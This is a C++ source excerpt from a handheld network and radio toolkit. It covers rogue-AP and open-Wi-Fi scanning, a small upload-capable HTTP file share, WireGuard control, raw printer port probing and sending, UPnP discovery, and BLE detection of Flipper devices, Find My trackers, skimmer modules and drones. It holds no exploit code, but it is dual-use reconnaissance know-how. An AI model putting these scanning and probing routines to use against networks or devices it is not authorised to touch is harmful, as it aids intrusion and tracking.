                for (const auto& s : kv.second) row.details.push_back({"SSID", s});
                rows.push_back(std::move(row));
            }
            for (const auto& kv : bssids_by_ssid) {
                if (kv.second.size() < 2) continue;
                screen::WardriveRow row;
                row.key = "s:" + kv.first;
                row.name = kv.first;
                row.radio = "wifi";
                row.mark = "MULTI";
                // Prefer the strongest sighting among the BSSIDs for this SSID.
                int best = -999;
                for (const auto& b : kv.second) {
                    const auto it = latest.find(b);
                    if (it == latest.end()) continue;
                    if (it->second.rssi > best) {
                        best = it->second.rssi;
                        row.channel = it->second.channel < 0 ? "-" : std::to_string(it->second.channel);
                        row.rssi = std::to_string(it->second.rssi);
                    }
                }
                row.details.push_back({"SSID", kv.first});
                row.details.push_back({"BSSIDs", std::to_string(kv.second.size())});
                for (const auto& b : kv.second) row.details.push_back({"BSSID", b});
                rows.push_back(std::move(row));
            }
            std::sort(rows.begin(), rows.end(), [](const screen::WardriveRow& a, const screen::WardriveRow& b) {
                return a.name < b.name;
            });
            const size_t flagged = rows.size();
            set_rows(std::move(rows));
            status(sfmt(tr("scan %d: %zu APs, %zu flagged"), scans, aps.size(), flagged));
            sleep_cancel(cancel, 3000);
        }
    };
}

Screen make_pineap_hunter(VM& vm, AssetManager& assets) {
    return std::make_unique<screen::WardriveScreen>(vm, assets, tr("PineAP Hunter"), N_("Name"), pineap_table_worker());
}

struct WifiCache {
    std::mutex mu;
    std::vector<platform::WifiAp> aps;
};

WifiCache& wifi_cache() {
    static WifiCache c;
    return c;
}

std::vector<platform::WifiAp> cached_aps(bool open_only) {
    auto& c = wifi_cache();
    std::lock_guard<std::mutex> lock(c.mu);
    std::vector<platform::WifiAp> out;
    for (const auto& ap : c.aps) {
        if (!open_only || ap.open) out.push_back(ap);
    }
    return out;
}

std::string ap_summary(const platform::WifiAp& ap) {
    return sfmt("%s %ddBm ch%d%s", ap.ssid.empty() ? "<hidden>" : shorten(ap.ssid, 18).c_str(), ap.rssi, ap.channel,
                ap.open ? " open" : "");
}

Worker wifi_scan_worker(bool open_only) {
    return [open_only](Cancel& cancel, const Log& log, const Status& status) {
        status("scanning...");
        std::string err;
        auto aps = platform::wifi_scan(err, cancel_ptr(cancel));
        if (aps.empty() && !err.empty()) {
            log("scan error: " + err);
            return;
        }
        std::sort(aps.begin(), aps.end(), [](const platform::WifiAp& a, const platform::WifiAp& b) { return a.rssi > b.rssi; });
        {
            auto& c = wifi_cache();
            std::lock_guard<std::mutex> lock(c.mu);
            c.aps = aps;
        }
        int shown = 0;
        for (const auto& ap : aps) {
            if (open_only && !ap.open) continue;
            ++shown;
            log(ap_summary(ap));
        }
        if (shown == 0) log(open_only ? "no open networks" : "no networks");
        log("Esc, then reopen the tool to pick one");
        status(sfmt(tr("%d found"), shown));
    };
}

Worker wifi_connect_worker(std::string ssid) {
    return [ssid](Cancel&, const Log& log, const Status& status) {
        status(sfmt(tr("connecting to %s"), ssid.c_str()));
        std::string err;
        // Uses a saved NetworkManager profile when present (no password re-prompt).
        if (platform::wifi_connect_known(ssid, err)) {
            log("connected to " + ssid);
        } else {
            log("connect failed: " + err);
        }
    };
}

Screen make_open_networks(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::OpenNetworks;
    if (st.name == "connect") return make_run(vm, assets, tr("Connect"), wifi_connect_worker(st.arg));

    // Live table of open APs only — same chrome as Wi-Fi Connect. Enter opens
    // Connect / Details. No scan-then-reopen step.
    auto scr = std::make_unique<screen::WardriveScreen>(
        vm, assets, tr("Open networks"), "SSID",
        [](Cancel& cancel, const screen::WardriveScreen::RowsFn& set_rows,
           const screen::WardriveScreen::StatusFn& status) {
            struct Seen {
                int rssi{-127};
                int hits{0};
                screen::WardriveRow row;
            };
            std::map<std::string, Seen> seen;
            int scans = 0;
            bool ever = false;
            auto shown = [](const std::string& s) { return s.empty() ? std::string("\xE2\x80\x94") : s; };
            status("scanning...");
            while (!cancel) {
                std::string err;
                const auto aps = platform::wifi_scan(err, cancel_ptr(cancel));
                if (cancel) break;
                if (!aps.empty()) ever = true;
                ++scans;
                for (const auto& ap : aps) {
                    if (!ap.open || ap.ssid.empty()) continue;
                    const std::string id = ap.bssid.empty() ? ap.ssid : ap.bssid;
                    Seen& s = seen["w:" + id];
                    ++s.hits;
                    s.rssi = ap.rssi;
                    const auto tag = platform::classify_wifi(ap);
                    screen::WardriveRow row;
                    row.key = "w:" + id;
                    row.name = ap.ssid;
                    row.mac = ap.bssid;
                    row.vendor = tag.vendor;
                    row.confidence = std::to_string(tag.confidence) + "%";
                    row.channel = ap.channel < 0 ? "-" : std::to_string(ap.channel);
                    row.rssi = std::to_string(ap.rssi);
                    row.mark = tag.tag.empty() ? "OPN" : tag.tag;
                    row.radio = "wifi";
                    row.details = {
                        {"Type", tag.label},
                        {"Device", row.mark},
                        {"MAC", shown(ap.bssid)},
                        {"Vendor", shown(tag.vendor)},
                        {"Confidence", row.confidence},
                        {"SSID", ap.ssid},
                        {"BSSID", shown(ap.bssid)},
                        {"Channel", row.channel},
                        {"RSSI", sfmt("%d dBm", ap.rssi)},
                        {"Security", "open"},
                        {"Open", "yes"},
                        {"Seen", std::to_string(s.hits)},
                    };
                    s.row = std::move(row);
                }
                std::vector<const Seen*> order;
                for (const auto& kv : seen) order.push_back(&kv.second);
                std::sort(order.begin(), order.end(), [](const Seen* a, const Seen* b) {
                    if (a->rssi != b->rssi) return a->rssi > b->rssi;
                    return a->row.name < b->row.name;
                });
                std::vector<screen::WardriveRow> rows;
                for (const Seen* s : order) rows.push_back(s->row);
                set_rows(std::move(rows));
                status(ever ? sfmt(tr("%zu open  %d scans"), seen.size(), scans)
                            : (err.empty() ? "scanning..." : ("Wi-Fi: " + err)));
                if (!sleep_cancel(cancel, 1500)) break;
            }
        });
    auto* raw = scr.get();
    scr->set_row_menu([&vm, id, raw](const screen::WardriveRow& row) -> std::vector<view::widgets::ContextAction> {
        std::string ssid;
        for (const auto& kv : row.details) {
            if (kv.first == "SSID") ssid = kv.second;
        }
        std::vector<view::widgets::ContextAction> acts;
        if (!ssid.empty()) {
            acts.push_back({tr("Connect"), view::ICON_CH_WIFI,
                            [&vm, id, ssid]() { nav(vm, id, "connect", ssid); }});
        }
        acts.push_back({tr("Details"), view::ICON_INFO, [raw]() { raw->show_details(); }});
        acts.push_back(view::favorite_context_action(vm, {}));
        return acts;
    });
    return scr;
}

Screen make_ap_detail(VM& vm, AssetManager& assets, const Stage&) {
    // Live AP table; Enter expands the detail panel (no options menu / ResultList).
    return std::make_unique<screen::WardriveScreen>(
        vm, assets, tr("AP detail"), "SSID",
        [](Cancel& cancel, const screen::WardriveScreen::RowsFn& set_rows,
           const screen::WardriveScreen::StatusFn& status) {
            struct Seen {
                int rssi{-127};
                int hits{0};
                screen::WardriveRow row;
            };
            std::map<std::string, Seen> seen;
            int scans = 0;
            bool ever = false;
            auto shown = [](const std::string& s) { return s.empty() ? std::string("\xE2\x80\x94") : s; };
            status("scanning...");
            while (!cancel) {
                std::string err;
                const auto aps = platform::wifi_scan(err, cancel_ptr(cancel));
                if (cancel) break;
                if (!aps.empty()) ever = true;
                ++scans;
                for (const auto& ap : aps) {
                    const std::string id = ap.bssid.empty() ? ap.ssid : ap.bssid;
                    if (id.empty()) continue;
                    Seen& s = seen["w:" + id];
                    ++s.hits;
                    s.rssi = ap.rssi;
                    const auto tag = platform::classify_wifi(ap);
                    const std::string sec =
                        ap.open ? "open" : (ap.security_raw.empty() ? ap.security : ap.security_raw);
                    screen::WardriveRow row;
                    row.key = "w:" + id;
                    row.name = ap.ssid.empty() ? "(hidden)" : ap.ssid;
                    row.mac = ap.bssid;
                    row.vendor = tag.vendor;
                    row.confidence = std::to_string(tag.confidence) + "%";
                    row.channel = ap.channel < 0 ? "-" : std::to_string(ap.channel);
                    row.rssi = std::to_string(ap.rssi);
                    row.mark = tag.tag;
                    row.radio = "wifi";
                    row.details = {
                        {"SSID", row.name},
                        {"MAC", shown(ap.bssid)},
                        {"BSSID", shown(ap.bssid)},
                        {"Device", tag.tag},
                        {"Vendor", shown(tag.vendor)},
                        {"Confidence", row.confidence},
                        {"Channel", row.channel},
                        {"RSSI", sfmt("%d dBm", ap.rssi)},
                        {"Security", sec},
                        {"Open", ap.open ? "yes" : "no"},
                        {"Seen", std::to_string(s.hits)},
                    };
                    s.row = std::move(row);
                }
                std::vector<const Seen*> order;
                for (const auto& kv : seen) order.push_back(&kv.second);
                std::sort(order.begin(), order.end(), [](const Seen* a, const Seen* b) {
                    if (a->rssi != b->rssi) return a->rssi > b->rssi;
                    return a->row.name < b->row.name;
                });
                std::vector<screen::WardriveRow> rows;
                for (const Seen* s : order) rows.push_back(s->row);
                set_rows(std::move(rows));
                status(ever ? sfmt(tr("%zu APs  %d scans"), seen.size(), scans)
                            : (err.empty() ? "scanning..." : ("Wi-Fi: " + err)));
                if (!sleep_cancel(cancel, 1500)) break;
            }
        });
}

// ---------------------------------------------------------------------------------------------
// Net tools: File share / Dead drop (tiny HTTP server)
// ---------------------------------------------------------------------------------------------

std::string url_decode(const std::string& s) {
    std::string out;
    for (size_t i = 0; i < s.size(); ++i) {
        if (s[i] == '%' && i + 2 < s.size() && std::isxdigit(static_cast<unsigned char>(s[i + 1])) &&
            std::isxdigit(static_cast<unsigned char>(s[i + 2]))) {
            out.push_back(static_cast<char>(std::strtol(s.substr(i + 1, 2).c_str(), nullptr, 16)));
            i += 2;
        } else if (s[i] == '+') {
            out.push_back(' ');
        } else {
            out.push_back(s[i]);
        }
    }
    return out;
}

std::string url_encode(const std::string& s) {
    std::string out;
    for (unsigned char c : s) {
        if (std::isalnum(c) || c == '-' || c == '_' || c == '.' || c == '~' || c == '/') out.push_back(static_cast<char>(c));
        else out += sfmt("%%%02X", c);
    }
    return out;
}

std::string html_escape(const std::string& s) {
    std::string out;
    for (char c : s) {
        switch (c) {
        case '&': out += "&amp;"; break;
        case '<': out += "&lt;"; break;
        case '>': out += "&gt;"; break;
        case '"': out += "&quot;"; break;
        default: out.push_back(c);
        }
    }
    return out;
}

void send_response(int fd, int code, const char* reason, const std::string& ctype, const std::string& body,
                   bool head_only = false) {
    std::string h = sfmt("HTTP/1.1 %d %s\r\nContent-Type: %s\r\nContent-Length: %zu\r\n"
                         "X-Content-Type-Options: nosniff\r\nConnection: close\r\n\r\n",
                         code, reason, ctype.c_str(), body.size());
    send_all(fd, h);
    if (!head_only) send_all(fd, body);
}

bool has_hidden_component(const std::string& rel) {
    std::stringstream ss(rel);
    std::string part;
    while (std::getline(ss, part, '/')) {
        if (!part.empty() && part[0] == '.') return true;
    }
    return false;
}

std::string dir_listing_html(const fs::path& dir, const std::string& url_path, bool writable) {
    std::vector<std::pair<std::string, bool>> entries;
    std::error_code ec;
    for (const auto& de : fs::directory_iterator(dir, ec)) {
        const std::string name = de.path().filename().string();
        if (name.empty() || name[0] == '.') continue;
        std::error_code ec2;
        entries.emplace_back(name, de.is_directory(ec2));
    }
    std::sort(entries.begin(), entries.end());
    std::string base = url_path;
    if (base.empty() || base.back() != '/') base.push_back('/');
    std::string h = "<!doctype html><meta charset=utf-8><title>kvxputerzero</title><h3>" + html_escape(base) + "</h3><ul>";
    if (base != "/") h += "<li><a href=\"../\">../</a></li>";
    for (const auto& e : entries) {
        h += "<li><a href=\"" + url_encode(base + e.first) + (e.second ? "/" : "") + "\">" + html_escape(e.first) +
             (e.second ? "/" : "") + "</a></li>";
    }
    h += "</ul>";
    if (writable) {
        h += "<hr><input type=file id=f><button onclick=\"var x=f.files[0];if(x)fetch('/'+encodeURIComponent(x.name),"
             "{method:'PUT',body:x}).then(r=>{alert(r.status==201?'uploaded':'failed '+r.status);location.reload()})\">"
             "Upload</button>";
    }
    return h;
}

void serve_file(int fd, const std::string& path, bool head_only, Cancel& cancel) {
    const int f = ::open(path.c_str(), O_RDONLY);
    if (f < 0) {
        send_response(fd, 404, "Not Found", "text/plain", "not found\n", head_only);
        return;
    }
    struct stat sb{};
    if (fstat(f, &sb) != 0 || !S_ISREG(sb.st_mode)) {
        ::close(f);
        send_response(fd, 404, "Not Found", "text/plain", "not found\n", head_only);
        return;
    }
    const std::string h = sfmt("HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: %lld\r\n"
                               "X-Content-Type-Options: nosniff\r\nConnection: close\r\n\r\n",
                               static_cast<long long>(sb.st_size));
    send_all(fd, h);
    if (!head_only) {
        char buf[16384];
        while (!cancel) {
            const ssize_t n = ::read(f, buf, sizeof(buf));
            if (n <= 0 || !send_all(fd, buf, static_cast<size_t>(n))) break;
        }
    }
    ::close(f);
}

void accept_upload(int fd, const std::string& path, size_t content_length, const std::string& already, Cancel& cancel,
                   const Log& log) {
    constexpr size_t kMaxUpload = 64u * 1024u * 1024u;
    if (content_length > kMaxUpload) {
        send_response(fd, 413, "Payload Too Large", "text/plain", "too large\n");
        return;
    }
    const int f = ::open(path.c_str(), O_WRONLY | O_CREAT | O_EXCL, 0600);
    if (f < 0) {
        send_response(fd, errno == EEXIST ? 409 : 500, errno == EEXIST ? "Conflict" : "Error", "text/plain", "cannot create\n");
        return;
    }
    size_t got = std::min(already.size(), content_length);
    bool ok = ::write(f, already.data(), got) == static_cast<ssize_t>(got);
    char buf[16384];
    int idle = 0;
    while (ok && got < content_length && !cancel && idle < 100) {
        pollfd p{fd, POLLIN, 0};
        if (::poll(&p, 1, 100) <= 0) {
            ++idle;
            continue;
        }
        idle = 0;
        const ssize_t n = ::recv(fd, buf, std::min(sizeof(buf), content_length - got), 0);
        if (n <= 0) break;
        ok = ::write(f, buf, static_cast<size_t>(n)) == n;
        got += static_cast<size_t>(n);
    }
    ::close(f);
    if (ok && got == content_length) {
        log(sfmt("uploaded %zu bytes", got));
        send_response(fd, 201, "Created", "text/plain", "ok\n");
    } else {
        ::unlink(path.c_str());
        send_response(fd, 400, "Bad Request", "text/plain", "upload failed\n");
    }
}

void http_handle(int fd, const std::string& root, bool writable, Cancel& cancel, const Log& log, const std::string& peer) {
    std::string req;
    char buf[2048];
    int idle = 0;
    size_t head_end = std::string::npos;
    while (!cancel && idle < 30 && req.size() < 16384) {
        pollfd p{fd, POLLIN, 0};
        if (::poll(&p, 1, 100) <= 0) {
            ++idle;
            continue;
        }
        const ssize_t n = ::recv(fd, buf, sizeof(buf), 0);
        if (n <= 0) break;
        req.append(buf, static_cast<size_t>(n));
        head_end = req.find("\r\n\r\n");
        if (head_end != std::string::npos) break;
    }
    if (head_end == std::string::npos) {
        send_response(fd, 400, "Bad Request", "text/plain", "bad request\n");
        return;
    }
    const std::string head = req.substr(0, head_end);
    const std::string body_start = req.substr(head_end + 4);
    const auto lines = split_lines(head);
    const auto rl = split_ws(lines.empty() ? std::string() : lines[0]);
    if (rl.size() < 2) {
        send_response(fd, 400, "Bad Request", "text/plain", "bad request\n");
        return;
    }
    const std::string method = rl[0];
    std::string target = rl[1];
    const auto q = target.find('?');
    if (q != std::string::npos) target = target.substr(0, q);
    const std::string path = url_decode(target);
    log(method + " " + shorten(printable(path), 30) + " " + peer);
    if (path.empty() || path[0] != '/' || path.find('\0') != std::string::npos) {
        send_response(fd, 400, "Bad Request", "text/plain", "bad path\n");
        return;
    }
    const std::string rel = path.substr(1);
    if (has_hidden_component(rel)) {
        send_response(fd, 403, "Forbidden", "text/plain", "forbidden\n");
        return;
    }
    std::string err;
    const std::string abs = platform::resolve_under_root(root, rel, err);
    if (abs.empty()) {
        send_response(fd, 403, "Forbidden", "text/plain", "forbidden\n");
        return;
    }
    if (method == "GET" || method == "HEAD") {
        std::error_code ec;
        if (fs::is_directory(abs, ec)) {
            send_response(fd, 200, "OK", "text/html; charset=utf-8", dir_listing_html(abs, path, writable), method == "HEAD");
        } else if (fs::is_regular_file(abs, ec)) {
            serve_file(fd, abs, method == "HEAD", cancel);
        } else {
            send_response(fd, 404, "Not Found", "text/plain", "not found\n");
        }
    } else if (method == "PUT" && writable) {
        if (rel.empty() || rel.find('/') != std::string::npos) {
            send_response(fd, 400, "Bad Request", "text/plain", "flat names only\n");
            return;
        }
        size_t cl = 0;
        const std::string clv = header_value(head, "Content-Length");
        if (!clv.empty()) cl = static_cast<size_t>(std::strtoull(clv.c_str(), nullptr, 10));
        accept_upload(fd, abs, cl, body_start, cancel, log);
    } else {
        send_response(fd, 405, "Method Not Allowed", "text/plain", "not allowed\n");
    }
}

Worker http_share_worker(std::string root, bool writable, std::string label) {
    return [root, writable, label](Cancel& cancel, const Log& log, const Status& status) {
        auto listen = tools::file_share::listen_first_free(8080, 8099);
        if (listen.fd < 0) {
            log("listen failed: " + listen.error);
            if (!listen.occupant.empty()) log("port busy: " + listen.occupant);
            status("error");
            return;
        }
        if (!listen.occupant.empty()) log("skipped busy port: " + listen.occupant);
        log(label + " on :" + std::to_string(listen.port));
        log("root " + root);
        log(writable ? "PUT uploads enabled" : "read-only, dotfiles hidden");
        status(sfmt(tr("serving :%u"), listen.port));
        int served = 0;
        int lfd = listen.fd;
        while (!cancel) {
            std::string peer;
            int cfd = accept_poll(lfd, cancel, 250, &peer);
            if (cfd < 0) continue;
            http_handle(cfd, root, writable, cancel, log, peer);
            ::close(cfd);
            status(sfmt(tr("serving :%u (%d req)"), listen.port, ++served));
        }
        close_fd(lfd);
    };
}

// ---------------------------------------------------------------------------------------------
// Net tools: Roku / WireGuard / Printer / UPnP
// ---------------------------------------------------------------------------------------------

Screen make_roku(VM& vm, AssetManager& assets, const Stage& /*st*/) {
    return std::make_unique<screen::RokuScreen>(vm, assets);
}

std::string wg_prefix() {
    return geteuid() == 0 ? "" : "sudo -n ";
}

Screen make_wireguard(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::WireGuard;
    const std::string conf = tools::config_file("wg0.conf");
    if (st.name == "help") {
        return make_info(vm, assets, tr("WireGuard help"),
                         sfmt(tr("# Config\n%s\n\n"
                                 "Copy your wg config there (chmod 600).\n"
                                 "Interface name = wg0.\n\n"
                                 "# Notes\n"
                                 "- wg-quick needs root: uses `sudo -n` unless run as root.\n"
                                 "- Needs wireguard-tools installed."), conf.c_str()));
    }
    if (st.name == "up" || st.name == "down" || st.name == "status") {
        std::string cmd;
        if (st.name == "status") {
            cmd = wg_prefix() + "wg show";
        } else {
            if (!fs::exists(conf)) {
                return make_info_card(vm, assets, "WireGuard",
                                      {{N_("config"), conf}, {N_("hint"), tr("Copy your wg0.conf there first.")}}, N_("missing"),
                                      view::StatusPillKind::Missing);
            }
            cmd = "timeout 30 " + wg_prefix() + "wg-quick " + st.name + " " + shell_quote(conf);
        }
        return make_run(vm, assets, "WireGuard " + st.name, shell_worker("wg " + st.name, cmd));
    }
    std::vector<MenuEntry> e;
    e.push_back(stage_entry(vm, id, tr("Status (wg show)"), "status"));
    e.push_back(stage_entry(vm, id, trc("WireGuard", "Up"), "up"));
    e.push_back(stage_entry(vm, id, trc("WireGuard", "Down"), "down"));
    e.push_back(stage_entry(vm, id, tr("Config help"), "help"));
    return make_options(vm, assets, "WireGuard", std::move(e));
}

Screen make_printer_ports(VM& vm, AssetManager& assets, const std::string& ip) {
    auto scr = std::make_unique<screen::WardriveScreen>(
        vm, assets, tr("Printer ports"), N_("Service"),
        [ip](Cancel& cancel, const screen::WardriveScreen::RowsFn& set_rows,
             const screen::WardriveScreen::StatusFn& status) {
            struct P {
                uint16_t port;
                const char* name;
            };
            static const P kPorts[] = {
                {9100, "JetDirect/RAW"}, {515, "LPD"}, {631, "IPP"}, {80, "HTTP"}, {443, "HTTPS"}};
            std::vector<screen::WardriveRow> rows;
            for (const auto& p : kPorts) {
                if (cancel) break;
                status(sfmt(tr("probing %u"), p.port));
                const auto r = platform::tcp_probe(ip, p.port, 1000, false);
                screen::WardriveRow row;
                row.key = std::to_string(p.port);
                row.name = p.name;
                row.channel = std::to_string(p.port);
                row.mark = r.open ? "OPEN" : "closed";
                row.details = {{N_("Port"), std::to_string(p.port)}, {N_("Host"), ip}, {N_("Service"), p.name}};
                rows.push_back(std::move(row));
                set_rows(rows);
            }
            status(cancel ? "cancelled" : "done");
        });
    scr->set_show_rssi(false);
    scr->set_column_headers(N_("Port"), "", N_("State"));
    return scr;
}

Worker printer_send_worker(std::string ip, std::string path) {
    return [ip, path](Cancel& cancel, const Log& log, const Status& status) {
        std::string err;
        const std::string abs = platform::resolve_under_root(home_dir(), path, err);
        if (abs.empty()) {
            log("path rejected: " + err);
            return;
        }
        std::ifstream in(abs, std::ios::binary);
        if (!in) {
            log("cannot open " + abs);
            return;
        }
        std::error_code ec;
        const auto size = fs::file_size(abs, ec);
        if (ec || size > 8u * 1024u * 1024u) {
            log("file missing or larger than 8 MB");
            return;
        }
        status(sfmt(tr("connecting %s:%u"), ip.c_str(), 9100u));
        int fd = connect_tcp(ip, 9100, 4000, cancel, err);
        if (fd < 0) {
            log("connect failed: " + err);
            return;
        }
        char buf[4096];
        size_t sent = 0;
        while (in && !cancel) {
            in.read(buf, sizeof(buf));
            const auto n = in.gcount();
            if (n <= 0) break;
            if (!send_all(fd, buf, static_cast<size_t>(n))) {
                log("send failed");
                break;
            }
            sent += static_cast<size_t>(n);
            status(sfmt(tr("sent %zu/%ju"), sent, static_cast<uintmax_t>(size)));
        }
        close_fd(fd);
        log(sfmt("sent %zu bytes to %s", sent, ip.c_str()));
    };
}

Screen make_printer(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::Printer;
    if (st.name.empty()) {
        return ask_then(vm, assets, id, tr("Printer"), tr("printer IP"), read_config_value("printer_ip.txt", ""), "menu");
    }
    if (st.name == "menu") {
        const std::string ip = st.arg;
        if (!valid_host(ip)) return make_info(vm, assets, tr("Printer"), "Invalid IP");
        write_text_file(tools::config_file("printer_ip.txt"), ip + "\n");
        std::vector<MenuEntry> e;
        e.push_back(stage_entry(vm, id, tr("Check ports"), "ports", ip));
        e.push_back(stage_entry(vm, id, tr("Send file"), "askfile", ip));
        return make_options(vm, assets, sfmt(tr("Printer %s"), ip.c_str()), std::move(e));
    }
    if (st.name == "ports") return make_printer_ports(vm, assets, st.arg);
    if (st.name == "askfile") {
        const std::string ip = st.arg;
        return make_prompt(vm, assets, tr("Send file"), sfmt(tr("path under home -> %s"), (ip + ":9100").c_str()), "", [&vm, id, ip](const std::string& v) {
            nav(vm, id, "send", ip + "|" + trim(v));
        });
    }
    if (st.name == "send") {
        const auto bar = st.arg.find('|');
        if (bar == std::string::npos) return make_info(vm, assets, tr("Printer"), "Bad request");
        return make_run(vm, assets, tr("Print"), printer_send_worker(st.arg.substr(0, bar), st.arg.substr(bar + 1)));
    }
    return make_info(vm, assets, tr("Printer"), "Unknown step");
}

Screen make_upnp_list(VM& vm, AssetManager& assets) {
    auto scr = std::make_unique<screen::WardriveScreen>(
        vm, assets, tr("UPnP list"), N_("Location"),
        [](Cancel& cancel, const screen::WardriveScreen::RowsFn& set_rows,
           const screen::WardriveScreen::StatusFn& status) {
            status("M-SEARCH ssdp:all ...");
            std::string err;
            const auto hits = ssdp_search("ssdp:all", 4000, cancel, err);
            if (!err.empty()) {
                status("ssdp error: " + err);
                return;
            }
            std::vector<screen::WardriveRow> rows;
            std::set<std::string> seen;
            for (const auto& h : hits) {
                const std::string loc = h.location.empty() ? ("(" + h.from + ")") : h.location;
                if (!seen.insert(loc).second) continue;
                screen::WardriveRow row;
                row.key = loc;
                row.name = shorten(loc, 40);
                row.mark = "UPNP";
                row.details = {{N_("Location"), loc.empty() ? "-" : loc},
                               {N_("From"), h.from.empty() ? "-" : h.from},
                               {N_("Server"), h.server.empty() ? "-" : h.server},
                               {"ST", h.st.empty() ? "-" : h.st}};
                rows.push_back(std::move(row));
            }
            set_rows(std::move(rows));
            status(hits.empty() ? N_("no UPnP devices answered") : sfmt(trn("%zu location", "%zu locations", seen.size()), seen.size()));
        });
    scr->set_show_channel(false);
    scr->set_show_rssi(false);
    return scr;
}

// ---------------------------------------------------------------------------------------------
// BLE
// ---------------------------------------------------------------------------------------------

enum class BleMode { Scan, Hunter, Sniffer, Flipper, Airtag, Skimmer, DroneId };

std::string hex_digits(const std::string& s) {
    std::string out;
    for (char c : s) {
        if (std::isxdigit(static_cast<unsigned char>(c)))
            out.push_back(static_cast<char>(std::tolower(static_cast<unsigned char>(c))));
    }
    return out;
}

// Mirror Cardputer wall_of_airtag parseFindMy() / wall_of_flipper looksLikeFlipper().
struct FindMyInfo {
    uint8_t battery = 0xff;
    bool separated = false;
    std::string key_prefix;
};

bool parse_find_my_bytes(const uint8_t* md, size_t n, FindMyInfo& out) {
    // Firmware: cid LE at [0..1], type [2]==0x12, status [4].
    if (!md || n < 5) return false;
    const uint16_t cid = static_cast<uint16_t>(md[0] | (static_cast<uint16_t>(md[1]) << 8));
    if (cid != 0x004C) return false;
    if (md[2] != 0x12) return false;
    const uint8_t status = md[4];
    out.battery = static_cast<uint8_t>((status >> 6) & 0x03);
    out.separated = (status & 0x20) != 0;
    out.key_prefix.clear();
    if (n >= 8) {
        char buf[7];
        std::snprintf(buf, sizeof(buf), "%02X%02X%02X", md[5], md[6], md[7]);
        out.key_prefix = buf;
    }
    return true;
}

bool parse_find_my_mfg(const std::string& mfg_hex, FindMyInfo& out) {
    auto try_chunk = [&](const std::string& hex) -> bool {
        if (hex.size() < 10) return false;
        std::vector<uint8_t> raw;
        raw.reserve(hex.size() / 2);
        for (size_t i = 0; i + 1 < hex.size(); i += 2) {
            try {
                raw.push_back(static_cast<uint8_t>(std::stoul(hex.substr(i, 2), nullptr, 16)));
            } catch (...) {
                return false;
            }
        }
        return parse_find_my_bytes(raw.data(), raw.size(), out);
    };
    // Prefer per-entry parse (mfg records joined with ';').
    size_t pos = 0;
    while (pos < mfg_hex.size()) {
        const size_t semi = mfg_hex.find(';', pos);
        const std::string part =
            hex_digits(semi == std::string::npos ? mfg_hex.substr(pos) : mfg_hex.substr(pos, semi - pos));
        if (try_chunk(part)) return true;
        if (semi == std::string::npos) break;
        pos = semi + 1;
    }
    // Fallback: sliding window on concatenated hex (legacy).
    const std::string all = hex_digits(mfg_hex);
    for (size_t i = 0; i + 10 <= all.size(); ++i) {
        if (all.compare(i, 6, "4c0012") != 0) continue;
        if (try_chunk(all.substr(i))) return true;
    }
    return false;
}

bool parse_find_my_device(const platform::BleDevice& d, FindMyInfo& out) {
    // Prefer raw AD manufacturer field (Cardputer path).
    const auto& pl = d.adv_payload;
    size_t i = 0;
    while (i + 1 < pl.size()) {
        const uint8_t dlen = pl[i];
        if (dlen == 0) break;
        if (i + 1 + dlen > pl.size()) break;
        const uint8_t type = pl[i + 1];
        const uint8_t* v = pl.data() + i + 2;
        const uint8_t vlen = static_cast<uint8_t>(dlen - 1);
        if (type == 0xFF && vlen >= 5) {
            if (parse_find_my_bytes(v, vlen, out)) return true;
        }
        i += static_cast<size_t>(dlen) + 1;
    }
    return parse_find_my_mfg(d.mfg_hex, out);
}

bool payload_has_uuid16(const std::vector<uint8_t>& payload, uint16_t uuid) {
    // Exact copy of Cardputer wall_of_flipper::payloadHasUuid16().
    size_t i = 0;
    const size_t len = payload.size();
    while (i + 1 < len) {
        const uint8_t dlen = payload[i];
        if (dlen == 0) break;
        if (i + 1 + dlen > len) break;
        const uint8_t type = payload[i + 1];
        if (type == 0x02 || type == 0x03) {
            for (size_t j = 2; j + 1 <= static_cast<size_t>(dlen); j += 2) {
                const uint16_t u =
                    static_cast<uint16_t>(payload[i + j] | (static_cast<uint16_t>(payload[i + j + 1]) << 8));
                if (u == uuid) return true;
            }
        }
        i += static_cast<size_t>(dlen) + 1;
    }
    return false;
}

bool looks_like_flipper(const platform::BleDevice& d) {
    // Exact Cardputer looksLikeFlipper() logic.
    if (d.name.find("Flipper") != std::string::npos || d.name.find("flipper") != std::string::npos) {
        return true;
    }
    static const uint16_t kIds[] = {0x3080, 0x3081, 0x3082, 0x3083};
    for (uint16_t id : kIds) {
        char hex[5];
        std::snprintf(hex, sizeof(hex), "%04X", id);
        if (contains_ci(d.services, hex)) return true;
        char full[40];
        std::snprintf(full, sizeof(full), "0000%04x-0000-1000-8000-00805f9b34fb", id);
        if (contains_ci(d.services, full)) return true;
    }
    if (!d.adv_payload.empty()) {
        for (uint16_t id : kIds) {
            if (payload_has_uuid16(d.adv_payload, id)) return true;
        }
    }
    return false;
}

const char* find_my_battery_label(uint8_t batt) {
    switch (batt) {
    case 0:
        return "FULL";
    case 1:
        return "MED";
    case 2:
        return "LOW";
    case 3:
        return "CRIT";
    default:
        return "?";
    }
}

bool ble_matches(BleMode mode, const platform::BleDevice& d, std::string& tag) {
    switch (mode) {
    case BleMode::Flipper:
        tag = "FLIPPER";
        return looks_like_flipper(d);
    case BleMode::Airtag: {
        // Cardputer only accepts parseFindMy() hits (Apple mfg 0x004C type 0x12).
        FindMyInfo info;
        if (parse_find_my_device(d, info)) {
            tag = std::string("FINDMY ") + find_my_battery_label(info.battery) +
                  (info.separated ? " sep" : " near");
            if (!info.key_prefix.empty()) tag += " " + info.key_prefix;
            return true;
        }
        return false;
    }
    case BleMode::Skimmer: {
        tag = "SKIMMER?";
        static const char* kNames[] = {"hc-03", "hc-05", "hc-06", "hc-08", "bluetoothab", "linvor", "jdy-"};
        for (const char* n : kNames) {
            if (contains_ci(d.name, n)) return true;
        }
        return false;
    }
    case BleMode::DroneId:
        tag.clear();
        return platform::is_drone(platform::classify_ble(d));
    default:
        tag.clear();
        return true;
    }
}

// Very rough BLE range estimate from RSSI (log-distance path loss, ~-60 dBm @ 1 m).
// Only a hint — multipath and TX power vary a lot.
std::string est_distance_str(int rssi) {
    double d = std::pow(10.0, (-60.0 - rssi) / 20.0);
    if (d < 0.1) d = 0.1;
    if (d > 100.0) d = 100.0;
    return sfmt("~%.1f m", d);
}

